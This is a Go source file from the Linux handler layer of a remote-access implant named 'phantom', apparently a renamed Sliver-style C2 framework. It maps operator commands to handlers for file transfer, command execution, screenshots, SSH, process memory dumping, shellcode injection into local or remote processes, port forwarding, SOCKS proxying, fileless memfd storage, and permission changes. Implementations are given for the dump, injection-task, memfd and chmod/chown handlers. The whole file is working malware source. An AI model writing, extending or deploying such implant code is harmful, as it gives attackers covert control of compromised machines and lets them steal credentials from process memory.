package handlers


import (
	"fmt"
	"io/fs"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"
	"unsafe"

	"github.com/cryptdefender3232/phantom/implant/phantom/mount"
	"github.com/cryptdefender3232/phantom/implant/phantom/procdump"
	"github.com/cryptdefender3232/phantom/implant/phantom/taskrunner"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"

	"log"
)

var (
	linuxHandlers = map[uint32]RPCHandler{
		phantompb.MsgPsReq:              psHandler,
		phantompb.MsgTerminateReq:       terminateHandler,
		phantompb.MsgPing:               pingHandler,
		phantompb.MsgLsReq:              dirListHandler,
		phantompb.MsgDownloadReq:        downloadHandler,
		phantompb.MsgUploadReq:          uploadHandler,
		phantompb.MsgCdReq:              cdHandler,
		phantompb.MsgPwdReq:             pwdHandler,
		phantompb.MsgRmReq:              rmHandler,
		phantompb.MsgMkdirReq:           mkdirHandler,
		phantompb.MsgMvReq:              mvHandler,
		phantompb.MsgCpReq:              cpHandler,
		phantompb.MsgTaskReq:            taskHandler,
		phantompb.MsgIfconfigReq:        ifconfigLinuxHandler,
		phantompb.MsgExecuteReq:         executeHandler,
		phantompb.MsgExecuteChildrenReq: executeChildrenHandler,
		phantompb.MsgEnvReq:             getEnvHandler,
		phantompb.MsgSetEnvReq:          setEnvHandler,
		phantompb.MsgUnsetEnvReq:        unsetEnvHandler,

		phantompb.MsgScreenshotReq: screenshotHandler,

		phantompb.MsgNetstatReq:  netstatHandler,
		phantompb.MsgSideloadReq: sideloadHandler,

		phantompb.MsgReconfigureReq: reconfigureHandler,
		phantompb.MsgSSHCommandReq:  runSSHCommandHandler,
		phantompb.MsgProcessDumpReq: dumpHandler,
		phantompb.MsgMountReq:       mountHandler,
		phantompb.MsgGrepReq:        grepHandler,

		phantompb.MsgRegisterWasmExtensionReq:   registerWasmExtensionHandler,
		phantompb.MsgDeregisterWasmExtensionReq: deregisterWasmExtensionHandler,
		phantompb.MsgListWasmExtensionsReq:      listWasmExtensionsHandler,

		phantompb.MsgWGStartPortFwdReq:   wgStartPortfwdHandler,
		phantompb.MsgWGStopPortFwdReq:    wgStopPortfwdHandler,
		phantompb.MsgWGListForwardersReq: wgListTCPForwardersHandler,
		phantompb.MsgWGStartSocksReq:     wgStartSocksHandler,
		phantompb.MsgWGStopSocksReq:      wgStopSocksHandler,
		phantompb.MsgWGListSocksReq:      wgListSocksServersHandler,

		phantompb.MsgChmodReq:   chmodHandler,
		phantompb.MsgChownReq:   chownHandler,
		phantompb.MsgChtimesReq: chtimesHandler,

		phantompb.MsgMemfilesListReq: memfilesListHandler,
		phantompb.MsgMemfilesAddReq:  memfilesAddHandler,
		phantompb.MsgMemfilesRmReq:   memfilesRmHandler,
	}
)

func GetSystemHandlers() map[uint32]RPCHandler {
	return linuxHandlers
}

func dumpHandler(data []byte, resp RPCResponse) {
	procDumpReq := &phantompb.ProcessDumpReq{}
	err := proto.Unmarshal(data, procDumpReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}
	res, err := procdump.DumpProcess(procDumpReq.Pid)
	dumpResp := &phantompb.ProcessDump{Data: res.Data()}
	if err != nil {
		dumpResp.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
	}
	data, err = proto.Marshal(dumpResp)
	resp(data, err)
}

func mountHandler(data []byte, resp RPCResponse) {
	mountReq := &phantompb.MountReq{}
	err := proto.Unmarshal(data, mountReq)
	if err != nil {
		return
	}

	mountData, err := mount.GetMountInformation()
	mountResp := &phantompb.Mount{
		Info:     mountData,
		Response: &commonpb.Response{},
	}

	if err != nil {
		mountResp.Response.Err = err.Error()
	}

	data, err = proto.Marshal(mountResp)
	resp(data, err)
}

func taskHandler(data []byte, resp RPCResponse) {
	var err error
	task := &phantompb.TaskReq{}
	err = proto.Unmarshal(data, task)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	if task.Pid == 0 {
		err = taskrunner.LocalTask(task.Data, task.RWXPages)
	} else {
		err = taskrunner.RemoteTask(int(task.Pid), task.Data, task.RWXPages)
	}
	resp([]byte{}, err)
}

func getUid(fileInfo os.FileInfo) string {
	uid := int32(fileInfo.Sys().(*syscall.Stat_t).Uid)
	uid_str := strconv.FormatUint(uint64(uid), 10)
	usr, err := user.LookupId(uid_str)
	if err != nil {
		return ""
	}
	return usr.Name
}

func getGid(fileInfo os.FileInfo) string {
	gid := int32(fileInfo.Sys().(*syscall.Stat_t).Gid)
	gid_str := strconv.FormatUint(uint64(gid), 10)
	grp, err := user.LookupGroupId(gid_str)
	if err != nil {
		return ""
	}
	return grp.Name
}

func memfilesListHandler(_ []byte, resp RPCResponse) {

	pid := os.Getpid()
	path := fmt.Sprintf("/proc/%d/fd/", pid)
	dir, rootDirEntry, files, err := getDirList(path)

	timezone, offset := time.Now().Zone()
	dirList := &phantompb.Ls{Path: dir, Timezone: timezone, TimezoneOffset: int32(offset)}
	if err == nil {
		dirList.Exists = true
	} else {
		dirList.Exists = false
	}
	dirList.Files = []*phantompb.FileInfo{}
	rootDirInfo, err := rootDirEntry.Info()
	if err == nil {
		dirList.Files = append(dirList.Files, &phantompb.FileInfo{
			Name:    ".",
			Size:    rootDirInfo.Size(),
			ModTime: rootDirInfo.ModTime().Unix(),
			Mode:    rootDirInfo.Mode().String(),
			Uid:     getUid(rootDirInfo),
			Gid:     getGid(rootDirInfo),
			IsDir:   rootDirInfo.IsDir(),
		})
	}

	for _, dirEntry := range files {
		dirEntry.Name()

		fileInfo, err := dirEntry.Info()
		phantomFileInfo := &phantompb.FileInfo{}
		if err == nil {

			phantomFileInfo.Size = fileInfo.Size()
			phantomFileInfo.ModTime = fileInfo.ModTime().Unix()
			phantomFileInfo.Mode = fileInfo.Mode().String()
			if fileInfo.Mode()&os.ModeSymlink == os.ModeSymlink {

				link_str, err := os.Readlink(path + dirEntry.Name())
				if err == nil && strings.Contains(link_str, "/memfd:") {

					phantomFileInfo.Uid = getUid(fileInfo)
					phantomFileInfo.Gid = getGid(fileInfo)
					phantomFileInfo.Name = dirEntry.Name()
					phantomFileInfo.IsDir = dirEntry.IsDir()
					phantomFileInfo.Link = link_str

					dirList.Files = append(dirList.Files, phantomFileInfo)
				}
			}
		}
	}

	data, err := proto.Marshal(dirList)
	resp(data, err)
}

func memfilesAddHandler(_ []byte, resp RPCResponse) {

	var nrMemfdCreate int
	memfilesAdd := &phantompb.MemfilesAdd{}
	memfilesAdd.Response = &commonpb.Response{}

	memfdName := taskrunner.RandomString(8)
	memfd, err := syscall.BytePtrFromString(memfdName)
	if err != nil {
		log.Printf("Error during conversion: %s\n", err)
		return
	}
	if runtime.GOARCH == "386" {
		nrMemfdCreate = 356
	} else {
		nrMemfdCreate =
			319
	}

	fd, _, _ := syscall.Syscall(uintptr(nrMemfdCreate), uintptr(unsafe.Pointer(memfd)), 1, 0)
	fd_str := fmt.Sprintf("%d", fd)
	fd_int, _ := strconv.ParseInt(fd_str, 0, 64)
	memfilesAdd.Fd = fd_int

	data, err := proto.Marshal(memfilesAdd)
	resp(data, err)

}

func memfilesRmHandler(data []byte, resp RPCResponse) {

	memfilesRmReq := &phantompb.MemfilesRmReq{}
	err := proto.Unmarshal(data, memfilesRmReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	memfilesRm := &phantompb.MemfilesRm{}
	memfilesRm.Fd = memfilesRmReq.Fd
	memfilesRm.Response = &commonpb.Response{}

	pid := os.Getpid()
	fdPath := fmt.Sprintf("/proc/%d/fd/%d", pid, memfilesRmReq.Fd)
	fileInfo, err := os.Lstat(fdPath)

	if err == nil {

		if fileInfo.Mode()&os.ModeSymlink == os.ModeSymlink {
			link_str, err := os.Readlink(fdPath)
			if err == nil && strings.Contains(link_str, "/memfd:") {
				syscall.Close(int(memfilesRmReq.Fd))
			} else {
				memfilesRm.Response.Err = "file descriptor does not represent a memfd"
			}
		} else {
			memfilesRm.Response.Err = "file descriptor does not represent a symlink"
		}
	} else {
		memfilesRm.Response.Err = err.Error()
	}

	data, err = proto.Marshal(memfilesRm)
	resp(data, err)

}

func chmodHandler(data []byte, resp RPCResponse) {
	chmodReq := &phantompb.ChmodReq{}
	err := proto.Unmarshal(data, chmodReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	chmod := &phantompb.Chmod{}
	target, _ := filepath.Abs(chmodReq.Path)
	chmod.Path = target
	_, err = os.Stat(target)

	chmod.Response = &commonpb.Response{}
	if err == nil {
		octal, err := strconv.ParseInt(chmodReq.FileMode, 8, 32)
		if err == nil {

			setuid := octal & 04000
			setgid := octal & 02000
			setstcky := octal & 01000

			fileMode := os.FileMode(octal)

			if setuid > 0 {
				fileMode = fileMode | os.ModeSetuid
			}
			if setgid > 0 {
				fileMode = fileMode | os.ModeSetgid
			}
			if setstcky > 0 {
				fileMode = fileMode | os.ModeSticky
			}

			if chmodReq.Recursive {

				err := filepath.WalkDir(target, func(file string, d fs.DirEntry, err error) error {
					if err == nil {
						err = os.Chmod(file, fileMode)
						if err != nil {
							return err
						}
					} else {
						return err
					}
					return nil
				})
				if err != nil {
					chmod.Response.Err = err.Error()
				}

			} else {
				err = os.Chmod(target, fileMode)
				if err != nil {
					chmod.Response.Err = err.Error()
				}
			}
		} else {
			chmod.Response.Err = err.Error()
		}
	} else {
		chmod.Response.Err = err.Error()
	}

	data, err = proto.Marshal(chmod)
	resp(data, err)
}

func chownHandler(data []byte, resp RPCResponse) {

	var uid_str string
	var gid_str string
	var gid uint64
	var uid uint64
	var err error
	var usr *user.User
	var grp *user.Group

	chownReq := &phantompb.ChownReq{}
	err = proto.Unmarshal(data, chownReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	chown := &phantompb.Chown{}
	target, _ := filepath.Abs(chownReq.Path)
	chown.Path = target
	_, err = os.Stat(target)

	chown.Response = &commonpb.Response{}
	if err != nil {
		chown.Response.Err = err.Error()
		goto finished
	}

	uid_str = chownReq.Uid
	usr, err = user.Lookup(uid_str)
	if err != nil {
		chown.Response.Err = err.Error()
		goto finished
	}

	uid, err = strconv.ParseUint(usr.Uid, 10, 32)
	if err != nil {
		chown.Response.Err = err.Error()
		goto finished
	}

	gid_str = chownReq.Gid
	grp, err = user.LookupGroup(gid_str)
	if err != nil {
		chown.Response.Err = err.Error()
		goto finished
	}

	gid, err = strconv.ParseUint(grp.Gid, 10, 32)
	if err != nil {
		chown.Response.Err = err.Error()
		goto finished
	}

	if chownReq.Recursive {

		err := filepath.WalkDir(target, func(file string, d fs.DirEntry, err error) error {
			if err == nil {
				err = os.Chown(file, int(uid), int(gid))
				if err != nil {
					return err
				}
			} else {
				return err
			}
			return nil
		})
		if err != nil {
			chown.Response.Err = err.Error()
		}

	} else {

		err = os.Chown(target, int(uid), int(gid))
		if err != nil {
			chown.Response.Err = err.Error()
		}
	}

finished:
	data, err = proto.Marshal(chown)
	resp(data, err)
}
